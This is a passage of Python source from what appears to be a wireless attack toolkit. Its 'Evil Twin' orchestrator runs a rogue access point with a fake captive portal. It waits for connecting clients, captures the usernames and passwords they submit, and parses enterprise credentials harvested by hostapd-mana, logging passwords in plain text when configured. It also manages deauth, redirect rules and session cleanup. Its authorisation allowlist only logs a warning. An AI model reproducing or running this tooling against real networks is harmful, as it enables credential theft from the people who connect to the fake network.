        A DHCPACK is the strongest signal, but clients with static addresses
        (or an OS that probes immediately) may never trigger one. The first
        HTTP hit from the portal is therefore an equally valid readiness signal.
        """

        if not ((self._dhcp_seen or self._portal_hit) and self._redirect_installed):
            return
        if self.machine.state is not EvilTwinState.CLIENT_ASSOC:
            return
        detail = "DHCP lease confirmed" if self._dhcp_seen else "portal request observed"
        self._safe_emit(EvilTwinEvent.DHCP_LEASED, detail=detail)
        self._safe_emit(
            EvilTwinEvent.REDIRECT_INSTALLED,
            detail="HTTP redirect confirmed",
        )
        self._safe_emit(
            EvilTwinEvent.PORTAL_READY,
            detail=detail,
        )

    # -- credentials -------------------------------------------------------
    def _wait_for_credentials(self, config: EvilTwinConfig) -> None:
        assert self._portal is not None
        deadline = time.monotonic() + config.timeouts.credential_seconds
        while True:
            if self._stop.is_set():
                raise StopRequested("operator requested stop")
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                raise StateTimeout(
                    f"timed out after {config.timeouts.credential_seconds:.1f}s "
                    "waiting for portal credentials"
                )
            credential = self._portal.wait_for_credential(min(remaining, 0.5))
            if credential is not None:
                self._capture_credential(config, credential)
                return

    def _wait_for_more_credentials(self, config: EvilTwinConfig) -> None:
        assert self._portal is not None
        deadline = time.monotonic() + config.timeouts.credential_seconds
        while True:
            if self._stop.is_set():
                raise StopRequested("operator requested stop")
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                self.logger.info("credential collection window elapsed")
                self._safe_emit(EvilTwinEvent.STOP_REQUESTED, detail="collection window elapsed")
                return
            credential = self._portal.wait_for_credential(min(remaining, 0.5))
            if credential is not None:
                self._capture_credential(config, credential)

    def _capture_credential(self, config: EvilTwinConfig, credential: Credential) -> None:
        self._captured.append(credential)
        reveal = config.log_credentials
        self._record("credential", credential.to_record(reveal=reveal))
        self._safe_emit(
            EvilTwinEvent.CREDENTIAL_RECEIVED,
            detail=f"credential from {credential.client}",
        )
        if reveal:
            self.logger.debug(
                "captured credential from %s: user=%r password=%r",
                credential.client,
                credential.username,
                credential.password,
            )
        else:
            self.logger.info(
                "captured credential from %s (redacted; set log_credentials=true for DEBUG capture)",
                credential.client,
            )

    def _collect_enterprise_credentials(self, config: EvilTwinConfig) -> None:
        """Parse ``hostapd-mana`` credential output into structured records."""

        path = self._credout_path
        if path is None or not path.exists():
            return
        _secure_path(path, 0o600)
        try:
            text = path.read_text(encoding="utf-8", errors="replace")
        except OSError:
            self.logger.debug("could not read mana_credout %s", path, exc_info=True)
            return
        entries = parse_mana_credentials(text)
        for username, password in entries:
            credential = Credential(
                username=username,
                password=password,
                client="hostapd-mana",
            )
            self._captured.append(credential)
            self._record(
                "enterprise_credential",
                credential.to_record(reveal=config.log_credentials),
            )
            if config.log_credentials:
                self.logger.debug(
                    "captured enterprise credential: user=%r password=%r",
                    username,
                    password,
                )
            else:
                self.logger.info(
                    "captured enterprise credential for %r (redacted)",
                    username or "unknown identity",
                )
        if entries and self.machine.state in {
            EvilTwinState.PORTAL_ACTIVE,
            EvilTwinState.CRED_CAPTURED,
        }:
            self._safe_emit(
                EvilTwinEvent.CREDENTIAL_RECEIVED,
                detail=f"{len(entries)} enterprise credential(s) from hostapd-mana",
            )

    # -- state helpers -----------------------------------------------------
    def _emit(self, event: EvilTwinEvent, *, detail: str = "") -> None:
        previous = self.machine.state
        current = self.machine.emit(event, detail=detail)
        if current is previous:
            return
        self.logger.info("state %s -> %s (%s)", previous.value, current.value, detail or event.value)
        self._record(
            "state",
            {
                "previous": previous.value,
                "current": current.value,
                "event": event.value,
                "detail": detail,
            },
        )
        callback = self.options.event_callback
        if callback is not None:
            try:
                callback(current, detail)
            except Exception:  # pragma: no cover - UI callback boundary
                self.logger.debug("event callback failed", exc_info=True)

    def _safe_emit(self, event: EvilTwinEvent, *, detail: str = "") -> None:
        try:
            self._emit(event, detail=detail)
        except InvalidTransition:
            self.logger.debug(
                "ignoring %s in state %s", event.value, self.machine.state.value
            )

    def _record(self, kind: str, payload: dict[str, Any]) -> None:
        if self.store is None:
            return
        record: dict[str, Any] = {
            "ts": datetime.now(UTC).isoformat(),
            "kind": kind,
            "session": str(self._session_dir or ""),
        }
        record.update(payload)
        try:
            self.store.append(record)
        except (RuntimeError, OSError):
            self.logger.debug("could not write Evil Twin record", exc_info=True)

    # -- session paths / allowlist ----------------------------------------
    def _create_session_dir(self, config: EvilTwinConfig) -> Path:
        stamp = datetime.now(UTC).strftime("%Y%m%d_%H%M%S_%f")
        directory = Path(config.output_dir).expanduser() / f"session_{stamp}"
        directory.mkdir(parents=True, exist_ok=True)
        _secure_path(directory, 0o700)
        return directory

    def _session_state_path(self, config: EvilTwinConfig) -> Path:
        return Path(config.output_dir).expanduser() / _SESSION_STATE_FILE

    def _write_active_session(self, config: EvilTwinConfig) -> None:
        """Persist enough state to clean up if this process is SIGKILLed."""

        path = self._session_state_path(config)
        payload = {
            "pid": os.getpid(),
            "session_tag": self._session_tag,
            "session_dir": str(self._session_dir or ""),
            "monitor_interface": config.monitor_interface,
            "ap_interface": config.ap_interface,
            "portal_ip": config.portal.ip,
            "portal_netmask": config.portal.netmask,
            "started_at": datetime.now(UTC).isoformat(),
        }
        try:
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(json.dumps(payload), encoding="utf-8")
            _secure_path(path, 0o600)
        except OSError:
            self.logger.debug("could not write the active session state file", exc_info=True)
            return
        self._active_state_path = path

    def _clear_active_session(self) -> None:
        path = self._active_state_path
        self._active_state_path = None
        if path is not None:
            with contextlib.suppress(OSError):
                path.unlink()

    def _cleanup_stale_session(self, config: EvilTwinConfig) -> None:
        """Remove rules/addresses left behind by a killed session."""

        path = self._session_state_path(config)
        if not path.exists():
            return
        try:
            data = json.loads(path.read_text(encoding="utf-8"))
        except (OSError, ValueError):
            data = {}
        if not isinstance(data, dict):
            data = {}
        pid = int(data.get("pid") or 0)
        tag = str(data.get("session_tag") or "")
        if _pid_alive(pid):
            self.logger.warning(
                "another Evil Twin session (pid %s) is still active; "
                "leaving its rules and interfaces untouched",
                pid,
            )
            return

        self.logger.warning(
            "found stale Evil Twin session state from pid %s; cleaning up", pid
        )
        if tag:
            with contextlib.suppress(Exception):
                IptablesManager.remove_by_tag(
                    tag,
                    binary=config.iptables_binary,
                    logger=self.logger,
                )
        ap_interface = str(data.get("ap_interface") or "")
        portal_ip = str(data.get("portal_ip") or "")
        netmask = data.get("portal_netmask")
        if ap_interface and portal_ip and isinstance(netmask, int):
            ip_binary = find_tool(config.ip_binary) or config.ip_binary
            with contextlib.suppress(Exception):
                run_tool(
                    [
                        ip_binary,
                        "addr",
                        "del",
                        f"{portal_ip}/{netmask}",
                        "dev",
                        ap_interface,
                    ],
                    timeout=10,
                    sudo=True,
                )
        with contextlib.suppress(OSError):
            path.unlink()

    def _warn_if_not_allowlisted(self, config: EvilTwinConfig, target: TargetAP) -> None:
        allow_bssids = {value.strip().lower() for value in config.allowlist.bssids if value.strip()}
        allow_ssids = {value.strip() for value in config.allowlist.ssids if value.strip()}
        if not allow_bssids and not allow_ssids:
            return
        if target.bssid in allow_bssids or target.ssid in allow_ssids:
            return
        self.logger.warning(
            "target %s (%s) is not in evil_twin.allowlist; confirm authorization",
            target.ssid,
            target.bssid,
        )
        self._record(
            "allowlist_warning",
            {"bssid": target.bssid, "ssid": target.ssid},
        )

    # -- signals / cleanup -------------------------------------------------
    def _install_signals(self) -> None:
        for signum in (signal.SIGINT, signal.SIGTERM):
            try:
                self._old_handlers[signum] = signal.getsignal(signum)
                signal.signal(signum, self._handle_signal)
            except (ValueError, OSError):  # pragma: no cover - non-main thread
                self.logger.debug("could not install handler for signal %s", signum)

    def _restore_signals(self) -> None:
        for signum, handler in self._old_handlers.items():
            with contextlib.suppress(ValueError, OSError):  # pragma: no cover
                signal.signal(signum, handler)
        self._old_handlers.clear()

    def _handle_signal(self, signum: int, frame: FrameType | None) -> None:
        # Signal handlers must stay re-entrant-safe: only set the event and let
        # the state machine's bounded waits notice it and raise StopRequested.
        self.logger.warning("received signal %s; tearing down", signum)
        self._stop.set()

    def cleanup(self) -> None:
        """Stop every owned process and remove every rule; safe to call twice."""

        if self._cleanup_done:
            return
        self._cleanup_done = True
        self._stop.set()

        if self._portal is not None:
            with contextlib.suppress(Exception):
                self._portal.stop()
            self._portal = None
        if self._deauth is not None:
            with contextlib.suppress(Exception):
                self._deauth.stop()
            self._deauth = None
        for tailer in self._tailers:
            with contextlib.suppress(Exception):
                tailer.stop()
        self._tailers.clear()
        if self._iptables is not None:
            with contextlib.suppress(Exception):
                self._iptables.remove()
            self._iptables = None
        for process in reversed(self._processes):
            with contextlib.suppress(Exception):
                process.stop()
        self._processes.clear()
        for viewer in self._viewers:
            with contextlib.suppress(Exception):
                viewer.stop()
        self._viewers.clear()
        for watcher in self._watchers:
            if watcher.is_alive():
                watcher.join(timeout=1.0)
        self._watchers.clear()

        if self._ap_ip_added and self._effective is not None:
            ip_binary = find_tool(self._effective.ip_binary) or self._effective.ip_binary
            address = f"{self._effective.portal.ip}/{self._effective.portal.netmask}"
            with contextlib.suppress(Exception):
                run_tool(
                    [ip_binary, "addr", "del", address, "dev", self._effective.ap_interface],
                    timeout=10,
                    sudo=True,
                )
            self._ap_ip_added = False
        if self._nm_previous is not None and self._effective is not None:
            with contextlib.suppress(Exception):
                restore_network_manager(
                    self._effective.ap_interface, self._nm_previous
                )
            self._nm_previous = None
        if self._started and self._credout_path is not None and self._credout_path.exists():
            # Record it before the temp directory is removed; a configured
            # mana_credout normally lives in the persistent session directory.
            self._record(
                "enterprise_credentials",
                {"path": str(self._credout_path)},
            )
            if self._effective is not None:
                self._collect_enterprise_credentials(self._effective)
        if self._tempdir is not None:
            with contextlib.suppress(Exception):
                self._tempdir.cleanup()
            self._tempdir = None
        if self._session_dir is not None:
            _secure_path(self._session_dir, 0o700)
        self._clear_active_session()

        if self._started:
            self._record(
                "session_end",
                {
                    "state": self.machine.state.value,
                    "credentials_captured": len(self._captured),
                },
            )
            self._safe_emit(EvilTwinEvent.CLEANUP_DONE, detail="all processes stopped")
        self.logger.info("Evil Twin cleanup complete")

    def _result(self, state: EvilTwinState, message: str) -> EvilTwinResult:
        history = tuple(
            TransitionRecord(previous, current, event, detail)
            for previous, current, event, detail in self.machine.history
        )
        return EvilTwinResult(
            state=state,
            message=message,
            session_dir=self._session_dir,
            credentials_captured=len(self._captured),
            credential=self._captured[-1] if self._captured else None,
            pmkid_path=self._pmkid_path,
            history=history,
        )


def run_evil_twin(
    config: AppConfig,
    *,
    options: EvilTwinOptions | None = None,
    store: EvilTwinStore | None = None,
    logger: logging.Logger | None = None,
) -> EvilTwinResult:
    """Convenience entrypoint used by the CLI and shell."""

    return EvilTwinOrchestrator(
        config,
        options=options,
        store=store,
        logger=logger,
    ).run()
